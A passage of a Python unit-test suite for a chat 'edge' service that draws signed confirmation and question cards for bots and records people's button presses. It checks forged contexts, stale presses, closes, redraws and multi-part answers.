        self.assertIn("Confirmed by @alice or @bob", r["ephemeral_text"])
        self.assertEqual(self.records(), [])
        self.hit(e, card, "✅ Confirm", user="UB")
        got = self.mm.posts[card["id"]]
        self.assertEqual(got["props"]["aimost_confirm"]["by"], "bob")
        self.assertIn("✅ confirmed — @bob", got["message"])
        self.assertTrue(got["message"].endswith("✅ confirmed — @bob"), "the text the presser saw stays, with the outcome")
        self.assertEqual((got["props"]["attachments"], got["props"]["agent"]), ([], "deployer"))

    def test_a_second_press_on_an_answered_confirmation_is_not_recorded(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        ctx = dict(self.buttons(card)["❌ Cancel"])
        self.hit(e, card, "✅ Confirm", user="UA")
        code, r = e.handle_action({"user_id": "UB", "post_id": card["id"], "trigger_id": "T", "context": ctx})
        self.assertIn("already been answered", r["ephemeral_text"])
        self.assertEqual(len(self.records()), 1)

    def test_a_bot_request_becomes_an_edge_card(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        self.assertEqual((card["user_id"], card["channel_id"]), ("uEDGE", "C"))
        self.assertEqual(sorted(self.buttons(card)), ["✅ Confirm", "❌ Cancel"])
        meta = card["props"]["aimost_card"]
        self.assertEqual((meta["kind"], meta["id"], meta["requester"], meta["request"]), ("confirm", "c1c1c1c1", "BA", "RQ"))
        self.assertIn("@alice-deployer", card["message"].splitlines()[0], "the first line names the bot that asks")
        self.assertIn("ansible-playbook deploy.yml", card["message"])

    def test_the_card_names_the_life_the_request_asks(self):
        """(edge, "The edge publishes a card on its bot's request") ``life_s`` beside the description: the rule line
        names it; a request without it gets the default 15 minutes; one that is not a life is refused."""
        e = self.edge()
        self.assertTrue(self.card(e, self.confirm_payload(life_s=3600))["message"].endswith("one action, 1 hour._"))
        self.assertTrue(self.card(e, self.confirm_payload(), rid="RQ2")["message"].endswith("one action, 15 minutes._"))
        for i, bad in enumerate((0, -1, "3600", True, 8 * 24 * 3600)):
            self.request(self.confirm_payload(life_s=bad), rid=f"RB{i}")
            self.refused(self.serve(e, f"RB{i}"), "the life of the confirmation (life_s)")

    def test_the_card_is_drawn_in_the_requests_thread(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload(), root="ROOT")
        self.assertEqual(card["root_id"], "ROOT")

    def test_a_request_under_another_prefix_is_named(self):
        """(edge: "A props prefix mismatch is named") the edge names both keys and the setting, serves nothing, and the
        same request under its own key is served after."""
        from aimost import names
        e = self.edge()
        mine = names.PREFIX
        other = "chat" if mine != "chat" else "aimost"
        own, theirs = names.P("card_request"), other + "_card_request"
        now = int(time.time() * 1000)
        self.mm.post("RQ", "BA", {theirs: self.confirm_payload(), "agent": "deployer"}, "🗂 card request", create_at=now - 1000)
        self.assertEqual(self.serve(e), f"refused: props prefix mismatch — the request carries {theirs}, this edge reads "
                                        f"{own}: set AIMOST_PROPS_PREFIX={mine} for the bridge (or {mine} in "
                                        "<config>/props-prefix)")
        self.assertEqual(self.mm.requests("POST", r"^/posts$"), [], "no card")
        self.mm.post("RQ", "BA", {own: self.confirm_payload(), "agent": "deployer"}, "🗂 card request", create_at=now - 500)
        self.assertTrue(self.serve(e).startswith("card "), "not marked served: the same request under the edge's key")
        self.mm.post("R2", "BA", {own: self.confirm_payload(id="c2c2c2c2"), theirs: {}}, create_at=now)
        self.assertTrue(self.serve(e, "R2").startswith("card "), "the edge's own key is served, whatever else is there")
        self.mm.post("R3", "BA", {"agent": "deployer", "card_request": {}, "Chat_card_request": {}, "a_b_card_request": {}}, create_at=now)
        self.assertEqual(self.serve(e, "R3"), "refused: the post is not a card request")

    def test_a_request_of_another_author_is_refused(self):
        e = self.edge()
        self.request(self.confirm_payload())                                  # written by BA
        self.refused(self.serve(e, user="BB"))                                # called by BB
        self.assertEqual(self.mm.requests("POST", r"^/posts$"), [], "no card")

    def test_a_request_is_served_once_and_fresh(self):
        e = self.edge()
        self.request(self.confirm_payload())
        self.assertTrue(self.serve(e).startswith("card "))
        self.refused(self.serve(e))
        self.request(self.confirm_payload(), rid="OLD", age_ms=120_000)
        self.refused(self.serve(e, "OLD"))
        self.assertEqual(len(self.mm.requests("POST", r"^/posts$")), 1, "one card, not three")

    def test_a_request_from_another_channel_or_a_person_is_refused(self):
        e = self.edge()
        self.request(self.confirm_payload())
        self.refused(self.serve(e, channel="OTHER"))
        self.mm.post("RP", "UH", {"aimost_card_request": self.confirm_payload()}, create_at=int(time.time() * 1000))
        self.assertIn("not open to you", self.serve(e, "RP", user="UH"))      # a person: the registry says so, no card
        self.assertEqual(self.mm.requests("POST", r"^/posts$"), [])

    def test_a_request_that_fails_the_checks_is_refused(self):
        e = self.edge()
        bad = dict(CONFIRM_SPEC)
        del bad["do"]
        self.request(self.confirm_payload(spec=bad), rid="R1")
        self.refused(self.serve(e, "R1"))
        self.request(self.confirm_payload(to=["alice-deployer"]), rid="R2")
        self.refused(self.serve(e, "R2"))
        spec = json.loads(json.dumps(ASK_SPEC))
        spec["parts"][0]["options"] = ["x" * 41, "no"]
        self.request(self.ask_payload(spec=spec), rid="R3")
        self.refused(self.serve(e, "R3"))
        self.assertEqual(self.mm.requests("POST", r"^/posts$"), [])

    def test_cancel_is_no(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        code, _ = self.hit(e, card, "❌ Cancel")
        self.assertEqual(code, 200)
        (rec,) = self.records()
        self.assertEqual((rec["kind"], rec["answer"], rec["id"], rec["user_id"], rec["requester"], rec["author"]),
                         ("confirm", "no", "c1c1c1c1", "UA", "BA", "uEDGE"))

    def test_confirm_is_yes_and_the_card_is_closed_through_the_posts_api(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        self.hit(e, card, "✅ Confirm", user="UB")
        (rec,) = self.records()
        self.assertEqual((rec["answer"], rec["user_id"]), ("yes", "UB"))
        self.assertTrue(self.mm.requests("PUT", r"/posts/%s/patch" % card["id"]), "the edge edits its card itself")
        self.assertIn("✅ confirmed — @bob", self.mm.posts[card["id"]]["message"])
        self.assertEqual(self.mm.posts[card["id"]]["props"]["attachments"], [])
        self.assertEqual(self.mm.posts[card["id"]]["props"]["aimost_card"]["requester"], "BA", "the card keeps its meta")

    def test_a_press_on_a_bot_drawn_card_is_not_recorded(self):
        e = self.edge(EDGE_SECRET="s3")
        msg, atts = confirm.render_confirm_spec("c9c9c9c9", dict(CONFIRM_SPEC), [], "deployer", "edge:1", {"secret": "s3"})
        self.mm.post("DRAWN", "BA", {"attachments": atts, "agent": "deployer"}, msg)
        ctx = atts[0]["actions"][0]["integration"]["context"]
        code, r = e.handle_action({"user_id": "UA", "post_id": "DRAWN", "trigger_id": "T", "context": ctx})
        self.assertEqual(code, 200)
        self.assertIn("not drawn by the edge", r["ephemeral_text"])
        self.assertEqual(self.records(), [])

    def test_a_forged_button_context_is_refused(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        ctx = dict(self.buttons(card)["❌ Cancel"], answer="yes")           # a context changed on its way
        code, r = e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T", "context": ctx})
        self.assertEqual(self.records(), [])
        self.assertNotEqual(r, {})

    def test_a_card_edited_by_another_is_not_pressed(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        self.mm.posts[card["id"]]["edit_at"] = 999999            # someone edited it after the edge's last write
        self.hit(e, card, "✅ Confirm")
        self.assertEqual(self.records(), [])

    def test_close_and_redraw_act_only_on_the_edges_own_card_of_that_requester(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        self.request({"kind": "close", "card": card["id"], "outcome": "expired", "why": ""}, rid="R2", by="BB")
        self.refused(self.serve(e, "R2", user="BB"))
        self.mm.post("DRAWN", "BA", {"agent": "deployer"}, "🛡 a card a bot drew")
        self.request({"kind": "close", "card": "DRAWN", "outcome": "expired", "why": ""}, rid="R3")
        self.refused(self.serve(e, "R3"))
        self.assertEqual(self.mm.posts["DRAWN"]["message"], "🛡 a card a bot drew")
        self.request({"kind": "close", "card": card["id"], "outcome": "expired", "why": ""}, rid="R4")
        self.assertEqual(self.serve(e, "R4"), "card " + card["id"])
        self.assertIn("expired", self.mm.posts[card["id"]]["message"])
        self.assertEqual(self.mm.posts[card["id"]]["props"]["attachments"], [])
        self.request({"kind": "redraw", "card": card["id"]}, rid="R5", by="BB")
        self.refused(self.serve(e, "R5", user="BB"))

    def close(self, e, card, outcome, why="", rid="RC"):
        self.request({"kind": "close", "card": card["id"], "outcome": outcome, "why": why}, rid=rid)
        return self.serve(e, rid)

    def test_a_closed_confirmation_takes_no_press(self):
        """(edge, "A closed confirmation card takes no press") the close writes ``aimost_closed``; a press from a stale
        screen gets the closed text, no record and no change."""
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        stale = dict(self.buttons(card)["✅ Confirm"])
        self.assertEqual(self.close(e, card, "cancelled", "moot"), "card " + card["id"])
        got = self.mm.posts[card["id"]]
        self.assertEqual({k: got["props"]["aimost_closed"][k] for k in ("outcome", "why", "by")},
                         {"outcome": "cancelled", "why": "moot", "by": "alice-deployer"})
        self.assertIsInstance(got["props"]["aimost_closed"]["at"], int)
        self.assertEqual(got["props"]["attachments"], [])
        msg = got["message"]
        self.assertTrue(msg.endswith("⏹ cancelled: moot"), msg)
        code, r = e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T", "context": stale})
        self.assertEqual(r["ephemeral_text"], "⏹ This confirmation is closed: moot — the press is not taken")
        self.assertEqual(self.records(), [])
        self.assertEqual(self.mm.posts[card["id"]]["message"], msg)
        self.assertNotIn("aimost_confirm", self.mm.posts[card["id"]]["props"])

    def test_a_second_close_changes_nothing(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        self.close(e, card, "cancelled", "moot", rid="R1")
        msg = self.mm.posts[card["id"]]["message"]
        self.assertEqual(self.close(e, card, "expired", rid="R2"), "card " + card["id"])
        self.assertEqual(self.mm.posts[card["id"]]["message"], msg)
        self.assertEqual(self.mm.posts[card["id"]]["props"]["aimost_closed"]["outcome"], "cancelled")

    def test_a_confirmed_card_is_withdrawn(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        self.hit(e, card, "✅ Confirm", user="UA")
        pressed = self.mm.posts[card["id"]]["message"]
        self.assertEqual(self.close(e, card, "expired", rid="R1"), "card " + card["id"])
        self.assertEqual(self.mm.posts[card["id"]]["message"], pressed, "a close as expired of a pressed card: nothing")
        self.assertNotIn("aimost_closed", self.mm.posts[card["id"]]["props"])
        self.assertEqual(self.close(e, card, "cancelled", "the fix went into the next release", rid="R2"),
                         "card " + card["id"])
        got = self.mm.posts[card["id"]]
        self.assertIn("✅ confirmed — @alice", got["message"])
        self.assertTrue(got["message"].endswith("⏹ withdrawn: the fix went into the next release"), got["message"])
        self.assertEqual(got["props"]["aimost_closed"]["outcome"], "withdrawn")
        self.assertEqual(self.close(e, card, "cancelled", "again", rid="R3"), "card " + card["id"])
        self.assertEqual(self.mm.posts[card["id"]]["message"], got["message"], "withdrawn once")

    def test_a_declined_card_is_not_withdrawn(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        self.hit(e, card, "❌ Cancel", user="UA")
        msg = self.mm.posts[card["id"]]["message"]
        self.assertEqual(self.close(e, card, "cancelled", "moot"), "card " + card["id"])
        self.assertEqual(self.mm.posts[card["id"]]["message"], msg)
        self.assertNotIn("aimost_closed", self.mm.posts[card["id"]]["props"])

    def test_a_question_card_is_closed_as_cancelled(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.request({"kind": "close", "card": card["id"], "outcome": "cancelled", "why": "moot"}, rid="R2")
        self.assertEqual(self.serve(e, "R2"), "card " + card["id"])
        got = self.mm.posts[card["id"]]
        self.assertTrue(got["message"].startswith("⏹ Question cancelled: moot"), got["message"])
        self.assertEqual(got["props"]["aimost_cancelled"]["why"], "moot")

    def test_a_question_card_is_closed_as_answered(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        stale = next(iter(self.buttons(card).values()))
        own = dict(self.buttons(card)["✍️ own answer"])
        code, _ = e.handle_action({"user_id": "UB", "post_id": card["id"], "trigger_id": "T", "context": own})
        self.assertEqual(code, 200)
        dlg = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]
        self.request({"kind": "close", "card": card["id"], "outcome": "answered", "where": "terminal",
                      "why": "tonight"}, rid="R2")
        self.assertEqual(self.serve(e, "R2"), "card " + card["id"])
        got = self.mm.posts[card["id"]]
        self.assertTrue(got["message"].startswith("✅ Ответ дан в терминале: tonight"), got["message"])
        self.assertEqual(self.buttons(got), {}, "no button is left")
        mark = got["props"]["aimost_answered"]
        self.assertEqual((mark["where"], mark["answer"], mark["by"]), ("terminal", "tonight", "alice-deployer"))
        self.assertIsInstance(mark["at"], int)
        code, r = e.handle_action({"user_id": "UB", "post_id": card["id"], "trigger_id": "T", "context": stale})
        self.assertEqual(code, 200, r)
        self.assertIn("the press is not taken", r["ephemeral_text"])
        self.assertIn("answered in the terminal: tonight", r["ephemeral_text"])
        code, r = e.handle_dialog({"user_id": "UB", "state": dlg["state"], "submission": {"answer": "x"}})
        self.assertEqual(code, 200)
        self.assertIn("the press is not taken", r["errors"]["answer"])
        self.assertEqual(self.records(), [], "no press is recorded on an answered card")
        self.request({"kind": "close", "card": card["id"], "outcome": "cancelled", "why": "moot"}, rid="R3")
        self.assertEqual(self.serve(e, "R3"), "card " + card["id"])
        self.assertEqual(self.mm.posts[card["id"]]["message"], got["message"], "closed once")
        self.request({"kind": "redraw", "card": card["id"]}, rid="R4")
        self.refused(self.serve(e, "R4"), "closed")

    def test_an_answered_close_needs_an_answer_and_yields_to_a_press(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.request({"kind": "close", "card": card["id"], "outcome": "answered", "where": "terminal", "why": " "},
                     rid="R2")
        self.refused(self.serve(e, "R2"), "answer")
        option = next(c for n, c in self.buttons(card).items() if n not in ("✍️ own answer", "🚫 Decline"))
        self.press(e, card["id"], option, user="UB")
        self.assertTrue(self.mm.posts[card["id"]]["props"].get("aimost_answers"), "chat answered first")
        before = self.mm.posts[card["id"]]["message"]
        self.request({"kind": "close", "card": card["id"], "outcome": "answered", "where": "terminal",
                      "why": "tonight"}, rid="R3")
        self.assertEqual(self.serve(e, "R3"), "card " + card["id"])
        got = self.mm.posts[card["id"]]
        self.assertEqual(got["message"], before, "the card keeps its press")
        self.assertNotIn("aimost_answered", got["props"])

    def test_a_question_card_answered_in_the_panel_and_a_bad_answered_close(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.request({"kind": "close", "card": card["id"], "outcome": "answered", "why": "later"}, rid="R2")
        self.refused(self.serve(e, "R2"), "where")
        self.request({"kind": "close", "card": card["id"], "outcome": "answered", "where": "panel",
                      "why": "later"}, rid="R3")
        self.assertEqual(self.serve(e, "R3"), "card " + card["id"])
        self.assertTrue(self.mm.posts[card["id"]]["message"].startswith("✅ Ответ дан в панели: later"),
                        self.mm.posts[card["id"]]["message"])
        ccard = self.card(e, self.confirm_payload(), rid="R4")
        self.request({"kind": "close", "card": ccard["id"], "outcome": "answered", "where": "terminal",
                      "why": "x"}, rid="R5")
        self.refused(self.serve(e, "R5"), "question card")

    def test_two_parts_are_redrawn_by_the_edge(self):
        e = self.edge()
        spec = json.loads(json.dumps(SPEC2))
        spec["to"] = ["alice"]
        card = self.card(e, self.ask_payload(spec=spec, to=["alice"]))
        self.hit_part(e, card, 1, 2)
        got = self.mm.posts[card["id"]]
        self.assertIn("Chosen 1 of 2", got["message"])
        self.assertEqual(got["props"]["aimost_card"]["requester"], "BA", "a redraw keeps who asked")
        self.assertTrue(self.mm.requests("PUT", r"/posts/%s/patch" % card["id"]), "written by the edge through the posts API")
        self.hit_part(e, card, 2, 1)
        self.assertIn(questions.SEND, self.buttons(self.mm.posts[card["id"]]), "the edge's own last write does not stop "
                                                                                 "the next press")
        self.assertEqual(self.records(), [], "choices are not answers")

    # ── several questions: a press is a choice, "📨 Send answers" sends them all (questions: "Several questions …")
    def choosing_card(self, e):
        spec = json.loads(json.dumps(SPEC2))
        spec["to"] = ["alice"]
        return self.card(e, self.ask_payload(spec=spec, to=["alice"]))

    def test_a_choice_can_change_and_nothing_is_recorded_until_send(self):
        e = self.edge()
        card = self.choosing_card(e)
        self.hit_part(e, card, 1, 1)
        self.hit_part(e, card, 1, 2)                                     # changed
        got = self.mm.posts[card["id"]]
        names = [a["name"] for a in got["props"]["attachments"][0]["actions"]]
        self.assertEqual(names[:2], ["yes", "✅ no"], "the chosen button carries ✅, the others stay")
        self.assertNotIn(questions.SEND, self.buttons(got), "not every part has a choice yet")
        self.assertEqual((self.records(), got["props"].get("aimost_answers")), ([], None))
        self.assertEqual(got["props"]["aimost_choices"]["1"]["option"], 2)

    def test_send_records_every_part_under_one_batch(self):
        e = self.edge()
        card = self.choosing_card(e)
        self.hit_part(e, card, 1, 2)
        self.hit_part(e, card, 2, 1)
        code, r = self.hit(e, self.mm.posts[card["id"]], questions.SEND)
        self.assertEqual((code, r), (200, {}))
        recs = sorted(self.records(), key=lambda x: x["part"])
        self.assertEqual([(x["part"], x["option"], x["user_id"]) for x in recs], [("1", 2, "UA"), ("2", 1, "UA")])
        self.assertEqual({x["batch"] for x in recs}, {recs[0]["batch"]})
        self.assertEqual(recs[0]["batch_parts"], ["1", "2"])
        got = self.mm.posts[card["id"]]
        self.assertNotIn("aimost_choices", got["props"])
        self.assertEqual(sorted(got["props"]["aimost_answers"]), ["1", "2"])
        self.assertTrue(got["message"].split("\n", 1)[1].startswith("✅"), got["message"])

    def test_send_before_every_part_is_chosen_records_nothing(self):
        e = self.edge()
        card = self.choosing_card(e)
        self.hit_part(e, card, 1, 2)
        ctx = dict(self.part_ctx(card, 1, 2))
        ctx = {k: v for k, v in ctx.items() if k not in ("part", "option", "csig")}
        ctx["kind"] = "send"
        code, r = self.press(e, card["id"], ctx)
        self.assertEqual(r["ephemeral_text"], edgecards.NOT_ALL_CHOSEN)
        self.assertEqual(self.records(), [])

    def test_own_answer_in_several_questions_is_a_choice(self):
        e = self.edge()
        card = self.choosing_card(e)
        ctx = [c for c in self.buttons(card).values() if c.get("part") == 2 and c.get("custom")][0]
        e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T", "context": ctx})
        st = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]["state"]
        self.assertEqual(e.handle_dialog({"user_id": "UA", "state": st, "submission": {"answer": "after 18:00"}}),
                         (200, {}))
        got = self.mm.posts[card["id"]]
        self.assertEqual(self.records(), [], "a typed answer is a choice too, until sent")
        self.assertIn("✅ «after 18:00»", got["props"]["attachments"][1]["text"])
        self.assertIn("✅ " + questions.CUSTOM, self.buttons(got))
        self.hit_part(e, card, 2, 2)                                     # changed to a button
        self.assertNotIn("after 18:00", json.dumps(self.mm.posts[card["id"]]["props"]["attachments"], ensure_ascii=False))
        e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T", "context": ctx})
        st = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]["state"]
        e.handle_dialog({"user_id": "UA", "state": st, "submission": {"answer": "after 18:00"}})
        self.hit_part(e, card, 1, 1)
        self.hit(e, self.mm.posts[card["id"]], questions.SEND)
        recs = sorted(self.records(), key=lambda x: x["part"])
        self.assertEqual([(x["part"], x.get("option"), x.get("text")) for x in recs],
                         [("1", 1, None), ("2", None, "after 18:00")])

    def test_send_with_posts_off_keeps_the_records_in_the_card(self):
        e = self.edge(EDGE_PRESS_POSTS="off")
        card = self.choosing_card(e)
        self.hit_part(e, card, 1, 2)
        self.hit_part(e, card, 2, 1)
        self.hit(e, self.mm.posts[card["id"]], questions.SEND)
        self.assertEqual(self.records(), [], "no post in the thread")
        recs = attest.records(self.mm.posts.values(), "uEDGE", card["id"])
        self.assertEqual([(r["record"], r["part"]) for r in recs], [(card["id"] + ":1", "1"), (card["id"] + ":2", "2")])
        self.assertEqual(len({r["batch"] for r in recs}), 1)

    def test_a_second_send_is_already_sent(self):
        e = self.edge()
        card = self.choosing_card(e)
        self.hit_part(e, card, 1, 2)
        self.hit_part(e, card, 2, 1)
        stale = json.loads(json.dumps(self.mm.posts[card["id"]]))      # what a second 📨 read before the first wrote
        self.hit(e, stale, questions.SEND)
        self.assertEqual(len(self.records()), 2)
        props = dict(stale["props"])
        spec, meta = props["aimost_ask"], props["aimost_card"]
        code, r = edgecards._press_send(e, stale, props, spec, meta, "UA", "alice")
        self.assertEqual(r["ephemeral_text"], edgecards.ALREADY_SENT)
        code, r = self.hit(e, stale, questions.SEND)                     # a stale button pressed later
        self.assertEqual(r["ephemeral_text"], edgecards.ALREADY_SENT)
        self.assertEqual(len(self.records()), 2, "no second batch")

    def test_the_edge_draws_an_older_bridges_list_as_it_came(self):
        e = self.edge()
        spec = {"context": "1. Release\n2. Wait", "to": ["alice"],
                "parts": [{"title": "Q?", "text": "", "options": ["1", "2"]}, {"title": "R?", "text": "", "options": ["y", "n"]}]}
        card = self.card(e, self.ask_payload(spec=spec, to=["alice"]))
        self.assertIn("1. Release", card["message"], "drawn as the older bridge sent it, not refused")

    def test_the_own_answer_dialog_shows_the_meanings(self):
        e = self.edge()
        spec = {"context": "c", "to": ["bob"], "parts": [{"title": "p1", "text": "why", "options": ["go", "stop"],
                                                          "explain": ["deploy now", "wait"]}]}
        card = self.card(e, self.ask_payload(spec=spec))
        self.hit(e, card, questions.CUSTOM, user="UB")
        intro = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]["introduction_text"]
        self.assertTrue(intro.startswith("why\n\n**go** — deploy now\n**stop** — wait\n\n"), intro)

    def test_a_single_question_press_is_still_the_answer(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.hit(e, card, "yes", user="UB")
        self.assertEqual([r.get("batch") for r in self.records()], [None])
        self.assertEqual(self.mm.posts[card["id"]]["props"]["aimost_answers"]["1"]["option"], 1)

    def sink_spec(self, url, ctx=None):
        spec = json.loads(json.dumps(SPEC2))
        spec["to"] = ["alice"]
        spec["parts"][0]["actions"] = [{"name": "No, stop", "type": "button",
                                        "integration": {"url": url, "context": ctx or {"part": 2, "option": 1}}}]
        return spec

    def test_a_plugin_button_pointing_at_the_edge_is_refused(self):
        e = self.edge()
        for n, url in enumerate(("http://edge:1/action", "http://edge:1/action/", "http://EDGE:1/Action", "edge:1/action",
                                 "http://edge:1/other", "HTTP://Edge:1")):
            self.request(self.ask_payload(spec=self.sink_spec(url), to=["alice"]), rid=f"R{n}")
            self.refused(self.serve(e, f"R{n}"), "edge")
        self.assertEqual(self.mm.requests("POST", r"^/posts$"), [], "no card")

    def test_no_plugin_button_carries_the_edges_signature(self):
        e = self.edge()
        card = self.card(e, self.ask_payload(spec=self.sink_spec("http://plugin:9/press"), to=["alice"]))
        plugin = [a for att in card["props"]["attachments"] for a in att.get("actions") or []
                  if a["integration"]["url"] == "http://plugin:9/press"]
        self.assertEqual(len(plugin), 1)
        self.assertEqual(plugin[0]["integration"]["context"], {"part": 2, "option": 1}, "left as the plugin gave it")
        card = self.card(e, self.ask_payload(spec=self.sink_spec("http://plugin:9/press", {"csig": "x", "card": "y"}),
                                             to=["alice"]), rid="R2")
        ctx = [a for att in card["props"]["attachments"] for a in att.get("actions") or []
               if a["integration"]["url"] == "http://plugin:9/press"][0]["integration"]["context"]
        self.assertNotEqual(ctx.get("csig"), edgecards.sign(e, dict(ctx, card=card["props"]["aimost_card"]["nonce"])))

    def test_close_and_redraw_need_a_card_nobody_edited(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.mm.posts[card["id"]]["edit_at"] = 999999
        for n, body in enumerate(({"kind": "redraw"}, {"kind": "close", "outcome": "cancelled", "why": "x"})):
            self.request(dict(body, card=card["id"]), rid=f"R{n}")
            self.refused(self.serve(e, f"R{n}"), "edit")

    def test_redraw_signs_only_what_the_edge_published(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.mm.posts[card["id"]]["props"]["aimost_ask"]["parts"][0]["options"] = ["go", "stop"]   # a changed spec
        self.request({"kind": "redraw", "card": card["id"]}, rid="R2")
        self.refused(self.serve(e, "R2"), "spec")

    def test_redraw_after_decline_or_cancel_draws_no_buttons(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.hit(e, card, "🚫 Decline", user="UB")
        self.request({"kind": "redraw", "card": card["id"]}, rid="R2")
        self.refused(self.serve(e, "R2"), "closed")
        self.assertEqual(self.buttons(self.mm.posts[card["id"]]), {})
        card = self.card(e, self.ask_payload(), rid="R3")
        self.request({"kind": "close", "card": card["id"], "outcome": "cancelled", "why": "moot"}, rid="R4")
        self.serve(e, "R4")
        self.request({"kind": "redraw", "card": card["id"]}, rid="R5")
        self.refused(self.serve(e, "R5"), "closed")
        self.assertEqual(self.buttons(self.mm.posts[card["id"]]), {})

    def test_the_edge_without_a_card_key_does_not_start(self):
        err = self.edge(EDGE_MASTER=None, EDGE_SECRET="s3").check()
        self.assertIn("EDGE_CARD_SECRET", err or "")
        self.assertIsNone(self.edge(EDGE_MASTER=None, EDGE_SECRET="s3", EDGE_CARD_SECRET="c4rd").check())
        self.assertIsNone(self.edge(EDGE_SECRET="s3").check())
        from aimost import install
        text = (install.DATA / "config" / "edge.env.example").read_text()
        self.assertIn("EDGE_CARD_SECRET", text)

    def test_the_connection_template_does_not_say_edge_secret_signs_cards(self):
        from aimost import install
        text = (install.DATA / "config" / "connection.env.example").read_text()
        self.assertNotIn("signs question and confirmation buttons", text)

    def test_a_dialog_of_a_card_is_signed_with_the_card_key_not_edge_secret(self):
        import hashlib
        import hmac
        e = self.edge(EDGE_MASTER=None, EDGE_SECRET="s3", EDGE_CARD_SECRET="c4rd")
        st = {"post_id": "CA", "q": "ask-1"}
        body = json.dumps(st, sort_keys=True, ensure_ascii=False)
        by_secret = hmac.new(b"s3", ("dialog|" + body).encode(), hashlib.sha256).hexdigest()
        self.assertNotEqual(e.state_sig(st), by_secret, "a session can read EDGE_SECRET")

    def test_no_dead_constant(self):
        self.assertFalse(hasattr(edgecards, "CARD_BUTTON_KINDS"))

    # ── a sink's plugin writes a ``done`` mark into the card: an edit by another account, and a legitimate one
    def two_part_card(self, e, rid="RQ"):
        spec = json.loads(json.dumps(SPEC2))
        spec["to"] = ["alice"]
        spec["sink"] = "tracker"          # done marks are a sink's; a sink's question keeps press = answer
        return self.card(e, self.ask_payload(spec=spec, to=["alice"]), rid=rid)

    def plugin_writes(self, card, marks, edit_at=555555):
        post = self.mm.posts[card["id"]]
        post["props"]["aimost_answers"] = marks
        post["edit_at"] = edit_at

    DONE = {"option": 1, "by": "alice", "user_id": "UA", "at": 1, "done": "tracker"}

    def part_ctx(self, card, part, option=2):
        return [a["integration"]["context"] for att in self.mm.posts[card["id"]]["props"]["attachments"]
                for a in att.get("actions") or [] if a["integration"]["context"].get("part") == part
                and a["integration"]["context"].get("option") == option][0]

    def test_a_done_mark_of_a_plugin_does_not_stop_the_card(self):
        e = self.edge()
        card = self.two_part_card(e)
        self.plugin_writes(card, {"1": dict(self.DONE)})
        code, r = e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T", "context": self.part_ctx(card, 2)})
        self.assertEqual(len(self.records()), 1, r)
        self.assertEqual(self.mm.posts[card["id"]]["props"]["aimost_answers"]["1"]["done"], "tracker", "the mark stays")
        self.request({"kind": "redraw", "card": card["id"]}, rid="R2")
        self.assertEqual(self.serve(e, "R2"), "card " + card["id"])
        card = self.two_part_card(e, rid="R3")
        self.plugin_writes(card, {"1": dict(self.DONE)})
        self.request({"kind": "close", "card": card["id"], "outcome": "cancelled", "why": "moot"}, rid="R4")
        self.assertEqual(self.serve(e, "R4"), "card " + card["id"])
        self.assertIn("⏹ Question cancelled", self.mm.posts[card["id"]]["message"])

    def test_other_edits_of_a_card_stay_edits(self):
        e = self.edge()
        card = self.two_part_card(e)
        cid = card["id"]
        orig = json.loads(json.dumps(self.mm.posts[cid]))
        edits = {
            "message": lambda p: p.update(message=p["message"] + " (and more)"),
            "attachments": lambda p: p["props"]["attachments"][0]["actions"][0].update(name="renamed"),
            "spec": lambda p: p["props"]["aimost_ask"]["parts"][0].update(options=["go", "stop"]),
            "a non-done answer": lambda p: p["props"].update(aimost_answers={"1": {"option": 1, "by": "alice"}}),
            "a done mark removed with another added": lambda p: p["props"].update(aimost_answers={}),
        }
        for name, edit in edits.items():
            with self.subTest(name):
                self.mm.posts[cid] = json.loads(json.dumps(orig))
                edit(self.mm.posts[cid])
                self.mm.posts[cid]["edit_at"] = 777777
                code, r = e.handle_action({"user_id": "UA", "post_id": cid, "trigger_id": "T",
                                           "context": self.part_ctx(card, 2)})
                self.assertIn("changed by someone other than the edge", r["ephemeral_text"])
        self.assertEqual(self.records(), [])

    def test_a_done_mark_may_not_rewrite_an_answer_the_edge_took(self):
        e = self.edge()
        card = self.two_part_card(e)
        self.hit_part(e, card, 1, 2)                                    # the owner answered part 1 through the edge
        self.assertEqual(len(self.records()), 1)
        marks = json.loads(json.dumps(self.mm.posts[card["id"]]["props"]["aimost_answers"]))
        marks["1"] = dict(self.DONE, option=1)                          # the plugin rewrites it to say something else
        self.plugin_writes(card, marks)
        code, r = e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T", "context": self.part_ctx(card, 2)})
        self.assertIn("changed by someone other than the edge", r["ephemeral_text"])
        self.assertEqual(len(self.records()), 1)

    def test_a_done_mark_once_set_is_not_rewritten(self):
        from aimost import edgecards
        e = self.edge()
        card = self.two_part_card(e)
        ctx2 = self.part_ctx(card, 2)
        marks = json.loads(json.dumps(self.mm.posts[card["id"]]["props"].get("aimost_answers") or {}))
        marks["1"] = dict(self.DONE, option=1)
        self.plugin_writes(card, marks)                                 # the plugin marks part 1 done
